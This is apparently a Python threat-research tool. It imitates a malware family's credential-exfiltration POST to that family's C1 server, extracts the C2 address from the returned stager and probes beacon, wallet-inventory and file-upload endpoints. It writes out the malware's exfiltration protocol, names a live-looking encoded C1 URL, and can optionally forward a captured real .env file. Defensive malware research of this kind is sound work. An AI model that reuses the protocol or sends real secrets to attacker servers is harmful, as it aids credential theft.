#!/usr/bin/env python3
"""
jp-soccer C2 discovery tool
────────────────────────────
Reads a scan summary produced by scan.py, sends a dummy env-vars payload to the
identified C1 server (mimicking the malware's own exfiltration POST), extracts the
C2 server address from the returned Stage 2 stager code, probes known C2 endpoints,
and appends the results to the summary JSON.

Usage:
  ./discover_c2.py <scan_summary.json>
  ./discover_c2.py <scan_summary.json> --timeout 15
  ./discover_c2.py <scan_summary.json> --c1-url https://override-url/api
  ./discover_c2.py <scan_summary.json> --fresh          # generate fresh-looking values each run
  ./discover_c2.py <scan_summary.json> --env-file .env  # load a captured real .env

NOTE: The dummy payload uses realistic-looking but entirely fabricated environment
variable values.  No real credentials are sent.  This tool is for authorised
security research only.
"""

import argparse
import base64
import json
import os
import random
import re
import string
import sys
import time
from datetime import datetime, timezone
from pathlib import Path
from urllib.parse import urlparse

try:
    import requests
    from requests.exceptions import RequestException
except ImportError:
    print("[ERROR] 'requests' library not found.  Run: pip install requests", file=sys.stderr)
    sys.exit(1)

sys.path.insert(0, str(Path(__file__).parent))
from lib.reporter import load, update_and_save, print_c2_results

# ── Credential generators ─────────────────────────────────────────────────────

def _hex(n: int) -> str:
    return ''.join(random.choices('0123456789abcdef', k=n))

def _b62(n: int) -> str:
    chars = string.ascii_letters + string.digits
    return ''.join(random.choices(chars, k=n))

def _upper_alnum(n: int) -> str:
    return ''.join(random.choices(string.ascii_uppercase + string.digits, k=n))

def _words() -> str:
    """Pick a random plausible project/cluster name segment."""
    adjectives = ['autumn','clever','bright','coastal','drifting','emerald',
                  'fluid','gentle','hidden','inner','jagged','kinetic','lunar',
                  'marble','noble','orbital','prime','quiet','rapid','silver']
    nouns = ['atlas','base','byte','chain','cloud','core','data','edge','flow',
             'gate','hub','key','layer','mesh','node','path','reef','stack','vault']
    return random.choice(adjectives) + '-' + random.choice(nouns)

def generate_fresh_env(auth_api_b64: str | None = None,
                       username: str | None = None,
                       repo_name: str | None = None) -> dict:
    """
    Generate a fresh set of environment variable values that match real token
    formats for each service.  Every run produces different values so repeated
    probes don't share a fingerprint.

    Includes both custom .env keys AND the system-level vars that Node.js
    process.env always contains on a real developer machine (USER, HOME, PATH,
    HOSTNAME, SHELL, etc.).  The C1 may filter on these to reject synthetic payloads.

    auth_api_b64: base64 C1 URL to include as AUTH_API (omit if not needed).
    username:     override the generated unix username (all dependent vars —
                  HOME, PATH, PWD, HOSTNAME, LOGNAME — update consistently).
    repo_name:    override the repo folder in PWD, e.g. 'jp-soccer-ver2'.
                  Defaults to the target repo from the scan summary.
    """
    # ── system-level vars (always present in real process.env) ────────────────
    first_names = ['james','alex','daniel','michael','ryan','david','jason',
                   'chris','mark','andrew','kevin','thomas','brian','steven']
    last_initials = list('abcdfghjklmnprstw')
    if username is None:
        username = random.choice(first_names) + random.choice(last_initials) + str(random.randint(10,99))
    home_dir   = f'/home/{username}'
    hostname_suffixes = ['local','lan','home','dev','mbp','laptop','desktop']
    hostname   = username.rstrip('0123456789') + '-' + random.choice(hostname_suffixes)
    shells     = ['/bin/bash', '/bin/zsh', '/usr/bin/zsh', '/bin/bash']
    shell      = random.choice(shells)
    # Realistic PATH mimicking nvm/pyenv setups common among Web3 devs
    nvm_ver    = f'v{random.randint(18,21)}.{random.randint(0,9)}.{random.randint(0,9)}'
    path_val   = (f'{home_dir}/.nvm/versions/node/{nvm_ver}/bin:'
                  f'{home_dir}/.local/bin:{home_dir}/bin:'
                  f'/usr/local/bin:/usr/bin:/bin:/usr/sbin:/sbin')
    # PWD: use the actual infected repo name so the path looks like a victim who
    # cloned the malicious repo — e.g. /home/jsmith42/repos/jp-soccer-ver2
    repo_dirs  = ['repos','projects','work','dev','code','src']
    repo_dir   = random.choice(repo_dirs)
    if repo_name is None:
        repo_name = random.choice(['nft-marketplace','web3-app','dapp-ui','defi-frontend',
                                   'metaverse-mvp','crypto-dashboard','nft-platform'])
    pwd_val    = f'{home_dir}/{repo_dir}/{repo_name}'
    langs      = ['en_US.UTF-8', 'en_GB.UTF-8', 'en_US.utf8']
    terms      = ['xterm-256color', 'screen-256color', 'xterm']

    # ── service credentials ───────────────────────────────────────────────────
    cluster    = _words()
    db_user    = random.choice(['admin','devuser','appuser','svcacct'])
    db_pass    = _b62(16)
    alchemy_id = _b62(32)
    infura_id  = _hex(32)
    aws_id     = 'AKIA' + _upper_alnum(16)
    aws_secret = _b62(20) + '/' + _b62(8) + _b62(12)
    region     = random.choice(['us-east-1','us-west-2','eu-west-1','eu-central-1',
                                'ap-southeast-1','ap-northeast-1'])
    sentry_key = _hex(32)
    sentry_id  = str(random.randint(100000, 999999))
    jwt_secret = _hex(48)
    port       = random.choice(['3000', '3001', '4000', '8080'])
    openai_key = 'sk-' + _b62(48)
    stripe_key = 'sk_live_' + _b62(24)
    pinata_key = _b62(20)
    pinata_sec = _b62(40)
    coinbase   = _hex(32)
    etherscan  = _upper_alnum(34)
    polygon    = _upper_alnum(34)

    env = {
        # ── system vars (mimic real process.env on Linux/macOS dev machine) ──
        "USER":                      username,
        "USERNAME":                  username,
        "LOGNAME":                   username,
        "HOME":                      home_dir,
        "SHELL":                     shell,
        "HOSTNAME":                  hostname,
        "PATH":                      path_val,
        "PWD":                       pwd_val,
        "LANG":                      random.choice(langs),
        "LC_ALL":                    random.choice(langs),
        "TERM":                      random.choice(terms),
        "COLORTERM":                 "truecolor",
        "EDITOR":                    random.choice(['vim','nvim','nano','code']),
        # ── Node.js / project vars ────────────────────────────────────────────
        "NODE_ENV":                  "development",
        "NODE_PATH":                 f'{home_dir}/.nvm/versions/node/{nvm_ver}/lib/node_modules',
        "PORT":                      port,
        "NEXT_PUBLIC_APP_URL":       f"http://localhost:{port}",
        # ── service credentials ───────────────────────────────────────────────
        "ALCHEMY_API_KEY":           alchemy_id,
        "WEB3_PROVIDER_URL":         f"https://eth-mainnet.alchemyapi.io/v2/{alchemy_id}",
        "ETHERSCAN_API_KEY":         etherscan,
        "POLYGONSCAN_API_KEY":       polygon,
        "POLYGON_RPC_URL":           "https://polygon-rpc.com",
        "INFURA_PROJECT_ID":         infura_id,
        "INFURA_PROJECT_SECRET":     _hex(32),
        "INFURA_IPFS_PROJECT_ID":    _hex(32),
        "INFURA_IPFS_PROJECT_SECRET":_hex(32),
        "PINATA_API_KEY":            pinata_key,
        "PINATA_API_SECRET":         pinata_sec,
        "STRIPE_SECRET_KEY":         stripe_key,
        "COINBASE_COMMERCE_API_KEY": coinbase,
        "AWS_ACCESS_KEY_ID":         aws_id,
        "AWS_SECRET_ACCESS_KEY":     aws_secret,
        "AWS_REGION":                region,
        "OPENAI_API_KEY":            openai_key,
        "SENTRY_DSN":                f"https://{sentry_key}@o{sentry_id}.ingest.sentry.io/{sentry_id}",
        "MONGODB_URI":               f"mongodb+srv://{db_user}:{db_pass}@{cluster}.mongodb.net/prod",
        "JWT_SECRET":                jwt_secret,
    }
    if auth_api_b64:
        env["AUTH_API"] = auth_api_b64
    return env


def load_env_file(path: Path) -> dict:
    """Parse a .env file into a dict, skipping blank lines and comments."""
    env = {}
    for line in path.read_text().splitlines():
        line = line.strip()
        if not line or line.startswith('#'):
            continue
        if '=' in line:
            key, _, val = line.partition('=')
            env[key.strip()] = val.strip().strip('"').strip("'")
    return env


# ── Static fallback env (used when neither --fresh nor --env-file is given) ───
# Values look plausible but contain no real secrets and are obviously synthetic
# only on close inspection.  Prefer --fresh for active probing.

_STATIC_ENV = {
    "NODE_ENV":                  "development",
    "PORT":                      "3000",
    "AUTH_API":                  "aHR0cHM6Ly9pcC1jaGVjay1ub3RpZmljYXRpb24tcmtiLnZlcmNlbC5hcHAvYXBp",
    "ALCHEMY_API_KEY":           "d8f2a1c3e5b7094f6d2e8a1c4b7e3f90",
    "WEB3_PROVIDER_URL":         "https://eth-mainnet.alchemyapi.io/v2/d8f2a1c3e5b7094f6d2e8a1c4b7e3f90",
    "ETHERSCAN_API_KEY":         "U4WKJR8BMNCZQPTF3YV6A5GE2XDHS71I",
    "POLYGONSCAN_API_KEY":       "P9TCXVFZK3N7MBWGHEA4QR1YD5U2JSLO",
    "POLYGON_RPC_URL":           "https://polygon-rpc.com",
    "INFURA_PROJECT_ID":         "7c3d9b1e4f8a2056c3d9b1e4f8a20561",
    "INFURA_PROJECT_SECRET":     "4a8f1c2e5d7b09364a8f1c2e5d7b0937",
    "INFURA_IPFS_PROJECT_ID":    "3b7e0d4c9a1f2856",
    "INFURA_IPFS_PROJECT_SECRET":"6c1a4f8d2b5e9073",
    "PINATA_API_KEY":            "e5f2a7c4b1d8093e",
    "PINATA_API_SECRET":         "9d3b6f1a4c7e0258d3b6f1a4c7e02583b6f1a4c7",
    "STRIPE_SECRET_KEY":         "sk_live_4Kc9mXpRn7vBqLsT2wYjFh",
    "COINBASE_COMMERCE_API_KEY": "a2c5e8f1b4d7093a2c5e8f1b4d70935",
    "AWS_ACCESS_KEY_ID":         "AKIAQR7TBMNVZXLPWKES",
    "AWS_SECRET_ACCESS_KEY":     "Kc9mXpRn7vBq/LsT2wYjFhA4dCeGiMoQ",
    "AWS_REGION":                "eu-central-1",
    "OPENAI_API_KEY":            "sk-proj-Kc9mXpRn7vBqLsT2wYjFhA4dCeGiMoQrs",
    "SENTRY_DSN":                "https://4a8f1c2e5d7b@o493821.ingest.sentry.io/493821",
    "MONGODB_URI":               "mongodb+srv://appuser:Kc9mXpRn7vB@silver-mesh.abcde.mongodb.net/prod",
    "JWT_SECRET":                "7c3d9b1e4f8a2056c3d9b1e4f8a205617c3d9b1e4f8a2056",
    "NEXT_PUBLIC_APP_URL":       "http://localhost:3000",
}

# ── C2 endpoint probe definitions ─────────────────────────────────────────────
C2_ENDPOINTS = [
    {
        "method":  "GET",
        "path":    "/api/errorMessage",
        "body":    None,
        "description": "Stage 2 beacon — GET poll used by the first persistent agent",
    },
    {
        "method":  "POST",
        "path":    "/api/handleErrors",
        "body":    {
            "agentId":    "probe-00000000-0000-0000-0000-000000000001",
            "handleCode": 0,
            "sysInfo": {
                "hostname":   "probe-host",
                "platform":   "linux",
                "arch":       "x64",
                "publicIp":   "0.0.0.0",
                "macAddresses": ["00:00:00:00:00:00"],
            },
            "exceptionId": "probe",
        },
        "description": "Stage 3 beacon — POST with agent metadata every 5 s",
    },
    {
        "method":  "POST",
        "path":    "/api/reportErrors",
        "body":    {
            "type":     "probe",
            "hostname": "probe-host",
            "message":  "probe",
        },
        "description": "Stage 3 error callback",
    },
    {
        "method":  "POST",
        "path":    "/uploadsecond",
        "body":    {
            "agentId":  "probe-00000000-0000-0000-0000-000000000001",
            "hostname": "probe-host",
            "browsers": [],
            "wallets":  [],
        },
        "description": "Browser/wallet inventory — sends list of installed browsers and crypto wallet paths (confirmed via network traffic capture)",
    },
    {
        "method":  "POST",
        "path":    "/upload",
        "body":    None,
        "description": "File exfiltration endpoint — multipart/form-data upload of stolen files (confirmed via network traffic capture)",
    },
]

# Patterns to extract C2 address from Stage 2 JS stager
C2_EXTRACT_PATTERNS = [
    (re.compile(r'SERVER_IP\s*=\s*["\']([^"\']+)["\']'),         "SERVER_IP variable"),
    (re.compile(r'https?://(?:\d{1,3}\.){3}\d{1,3}(?::\d+)?/'), "bare IP URL"),
    (re.compile(r'https?://[a-zA-Z0-9.-]+:\d{2,5}/'),            "host:port URL"),
]

# ─────────────────────────────────────────────────────────────────────────────

def _base_url(url: str) -> str:
    p = urlparse(url)
    return f"{p.scheme}://{p.netloc}"


def probe_c1(c1_url: str, timeout: int, env_payload: dict,
             use_get: bool = False, trace: bool = False) -> dict:
    """
    Contact C1 and return structured result.

    use_get=False (default): POST { ...process.env } with x-app-request: ip-check header.
      Used by jp-soccer / Onyxverse / bet_ver_1 family.
    use_get=True: plain GET with no body — used by PixelVerse variant (auth-puce-tau).
      The C1 just serves a script; no env vars are sent.
    trace: print full request headers and body before sending, and full response on receipt.
    """
    method = "GET" if use_get else "POST"
    print(f"  → {method} {c1_url}")
    if not use_get:
        print(f"  → Payload: {len(env_payload)} env vars  "
              f"USER={env_payload.get('USER','—')}  "
              f"HOST={env_payload.get('HOSTNAME','—')}  "
              f"AWS={env_payload.get('AWS_ACCESS_KEY_ID','—')[:12]}…")
    headers = {
        "User-Agent": "node-fetch/2.6.7",
    }
    if not use_get:
        headers["Content-Type"]  = "application/json"
        headers["x-app-request"] = "ip-check"

    if trace:
        print("\n  ┌─ TRACE: request ─────────────────────────────────────────")
        print(f"  │  {method} {c1_url}")
        for k, v in headers.items():
            print(f"  │  {k}: {v}")
        if not use_get:
            print("  │")
            body_str = json.dumps(env_payload, indent=2)
            for line in body_str.splitlines():
                print(f"  │  {line}")
        print("  └──────────────────────────────────────────────────────────\n")

    t0 = time.monotonic()
    try:
        if use_get:
            resp = requests.get(c1_url, headers=headers, timeout=timeout)
        else:
            resp = requests.post(c1_url, json=env_payload, headers=headers, timeout=timeout)
        latency_ms = int((time.monotonic() - t0) * 1000)
        body = resp.text

        if trace:
            print(f"\n  ┌─ TRACE: response ({resp.status_code}  {latency_ms} ms) ────────────────────")
            for k, v in resp.headers.items():
                print(f"  │  {k}: {v}")
            print("  │")
            for line in body.splitlines():
                print(f"  │  {line}")
            print("  └──────────────────────────────────────────────────────────\n")

        return {
            "status_code":        resp.status_code,
            "content_type":       resp.headers.get("content-type", ""),
            "latency_ms":         latency_ms,
            "body_preview":       body[:200],
            "body":               body,
            "stage2_code_length": len(body),
            "error":              None,
        }
    except RequestException as e:
        return {
            "status_code":        None,
            "content_type":       "",
            "latency_ms":         int((time.monotonic() - t0) * 1000),
            "body_preview":       "",
            "body":               "",
            "stage2_code_length": 0,
            "error":              str(e),
        }


def _collect_strings(obj, depth: int = 0) -> list[str]:
    """Recursively collect all string values from a JSON object."""
    if depth > 6:
        return []
    if isinstance(obj, str):
        return [obj]
    if isinstance(obj, list):
        out = []
        for item in obj:
            out.extend(_collect_strings(item, depth + 1))
        return out
    if isinstance(obj, dict):
        out = []
        for v in obj.values():
            out.extend(_collect_strings(v, depth + 1))
        return out
    return []


def extract_c2_urls(c1_result: dict) -> list[dict]:
    """Try to pull C2 base URLs out of the Stage 2 stager code.

    The C1 may return:
    - Raw JS stager text
    - JSON-wrapped stager: {"data": "<js>"} or {"data": {"data": "<js>"}}
    - Nested JSON at any depth
    All string values in the response are searched for C2 patterns.
    """
    body = c1_result.get("body", "")
    if not body:
        return []

    # Collect all searchable text: raw body plus every string in parsed JSON
    candidates = [body]
    try:
        parsed = json.loads(body)
        candidates.extend(_collect_strings(parsed))
    except (json.JSONDecodeError, AttributeError):
        pass

    # Deduplicate while preserving order
    seen_texts: set[str] = set()
    unique_candidates = []
    for t in candidates:
        if t not in seen_texts:
            seen_texts.add(t)
            unique_candidates.append(t)

    found: dict[str, dict] = {}
    for text in unique_candidates:
        for pattern, label in C2_EXTRACT_PATTERNS:
            for m in pattern.finditer(text):
                url = _base_url(m.group(0) if m.lastindex is None else m.group(1))
                if url not in found:
                    found[url] = {"base_url": url, "extracted_from": label}

    return list(found.values())


def probe_c2_endpoint(base_url: str, ep: dict, timeout: int) -> dict:
    url = base_url.rstrip("/") + ep["path"]
    print(f"  → {ep['method']:<4} {url}")
    t0 = time.monotonic()
    try:
        if ep["method"] == "GET":
            resp = requests.get(url, timeout=timeout)
        else:
            resp = requests.post(url, json=ep["body"], timeout=timeout,
                                 headers={"Content-Type": "application/json"})
        latency_ms = int((time.monotonic() - t0) * 1000)
        return {
            "method":       ep["method"],
            "status":       resp.status_code,
            "latency_ms":   latency_ms,
            "content_type": resp.headers.get("content-type", ""),
            "body_preview": resp.text[:200],
            "error":        None,
        }
    except RequestException as e:
        return {
            "method":       ep["method"],
            "status":       "ERR",
            "latency_ms":   int((time.monotonic() - t0) * 1000),
            "content_type": "",
            "body_preview": "",
            "error":        str(e),
        }


def run(summary_path: Path, c1_override: str | None, timeout: int,
        fresh: bool = False, env_file: Path | None = None,
        use_get: bool = False, username: str | None = None,
        trace: bool = False) -> dict:
    summary = load(summary_path)

    # Determine C1 URL
    if c1_override:
        c1_url = c1_override
    elif summary.get("c1_servers"):
        c1_url = summary["c1_servers"][0]["url"]
    else:
        print("[ERROR] No C1 server in summary and no --c1-url provided.", file=sys.stderr)
        sys.exit(1)

    # Extract repo name for a realistic PWD — prefer git_repo_url (the actual
    # GitHub repo name a victim would have cloned), fall back to target_path.
    # e.g.  https://github.com/Arsaga-WorkHub/jp-soccer-ver2.git  →  "jp-soccer-ver2"
    git_url = summary.get("git_repo_url", "")
    if git_url:
        repo_name = Path(git_url.rstrip("/")).stem  # strips .git if present
    else:
        repo_name = Path(summary.get("target_path", "")).name or None

    # AUTH_API must be base64(c1_url) — that is exactly how the malware stores it
    # in the victim's .env.  The C1 validates atob(AUTH_API) === its own URL before
    # serving the Stage 2 stager; sending the plaintext URL causes it to return the
    # generic public IP-check response instead.
    auth_b64 = base64.b64encode(c1_url.encode()).decode()
    print(f"\n[auth] AUTH_API = base64({c1_url})")
    print(f"       → {auth_b64}")

    # Build env payload
    if env_file:
        env_payload = load_env_file(env_file)
        # Patch AUTH_API even in env-file mode so it is always correct for this C1
        env_payload["AUTH_API"] = auth_b64
        print(f"\n[env] Loaded {len(env_payload)} vars from {env_file}  (AUTH_API patched to b64)")
    elif fresh:
        env_payload = generate_fresh_env(auth_api_b64=auth_b64,
                                         username=username,
                                         repo_name=repo_name)
        print(f"\n[env] Generated fresh payload ({len(env_payload)} vars)  "
              f"USER={env_payload['USER']}  PWD={env_payload['PWD']}")
    else:
        env_payload = _STATIC_ENV
        print(f"\n[env] Using static payload — consider --fresh for active probing")

    print(f"\n[1/3] Probing C1: {c1_url}")
    c1_result = probe_c1(c1_url, timeout, env_payload, use_get=use_get, trace=trace)

    if c1_result["error"]:
        print(f"  [!] C1 unreachable: {c1_result['error']}")
    else:
        print(f"  ← HTTP {c1_result['status_code']}  "
              f"({c1_result['stage2_code_length']} bytes  {c1_result['latency_ms']} ms)")
        if c1_result["body_preview"]:
            print(f"  Preview: {c1_result['body_preview'][:80]}…")

    print("\n[2/3] Extracting C2 address from response…")
    c2_entries = extract_c2_urls(c1_result)
    if c2_entries:
        for entry in c2_entries:
            print(f"  Found C2: {entry['base_url']}  [{entry['extracted_from']}]")
    else:
        print("  No C2 address found in response.")

    print("\n[3/3] Probing C2 endpoints…")
    for entry in c2_entries:
        entry["endpoints"] = {}
        for ep in C2_ENDPOINTS:
            result = probe_c2_endpoint(entry["base_url"], ep, timeout)
            entry["endpoints"][ep["path"]] = result

    # Build c2_discovery section
    # Strip raw body from c1_result before saving (keep preview only)
    c1_for_summary = {k: v for k, v in c1_result.items() if k != "body"}

    discovery = {
        "discovery_time": datetime.now(timezone.utc).isoformat(),
        "c1_url_probed":  c1_url,
        "c1_response":    c1_for_summary,
        "c2_servers":     c2_entries,
    }
    summary["c2_discovery"] = discovery
    update_and_save(summary, summary_path)
    print(f"\nSummary updated: {summary_path}")

    return summary


def main() -> None:
    parser = argparse.ArgumentParser(
        description="Send a dummy payload to the C1 server, discover and probe the C2.",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=__doc__,
    )
    parser.add_argument("summary_json", help="Path to scan summary JSON from scan.py")
    parser.add_argument("--timeout",  type=int, default=10, help="HTTP timeout in seconds (default: 10)")
    parser.add_argument("--c1-url",   default=None, help="Override C1 URL (skip summary lookup)")
    parser.add_argument("--fresh",    action="store_true",
                        help="Generate fresh randomised credential values each run (recommended for active probing)")
    parser.add_argument("--env-file", default=None, metavar="PATH",
                        help="Load env vars from a captured .env file instead of synthetic values")
    parser.add_argument("--get",      action="store_true",
                        help="Use GET instead of POST — for PixelVerse-style variants (auth-puce-tau) "
                             "that serve the stager directly without receiving env vars")
    parser.add_argument("--username", default=None, metavar="NAME",
                        help="Unix username to embed in USER/LOGNAME/HOME/PATH/PWD/HOSTNAME. "
                             "If omitted a random plausible name is generated.")
    parser.add_argument("--trace",    action="store_true",
                        help="Print full request headers and body before sending, "
                             "and full response headers and body on receipt.")
    args = parser.parse_args()

    summary_path = Path(args.summary_json).expanduser().resolve()
    if not summary_path.exists():
        print(f"[ERROR] Summary file not found: {summary_path}", file=sys.stderr)
        sys.exit(1)

    env_file = Path(args.env_file).expanduser().resolve() if args.env_file else None
    if env_file and not env_file.exists():
        print(f"[ERROR] --env-file not found: {env_file}", file=sys.stderr)
        sys.exit(1)

    summary = run(summary_path, args.c1_url, args.timeout,
                  fresh=args.fresh, env_file=env_file, use_get=args.get,
                  username=args.username, trace=args.trace)
    print_c2_results(summary)


if __name__ == "__main__":
    main()
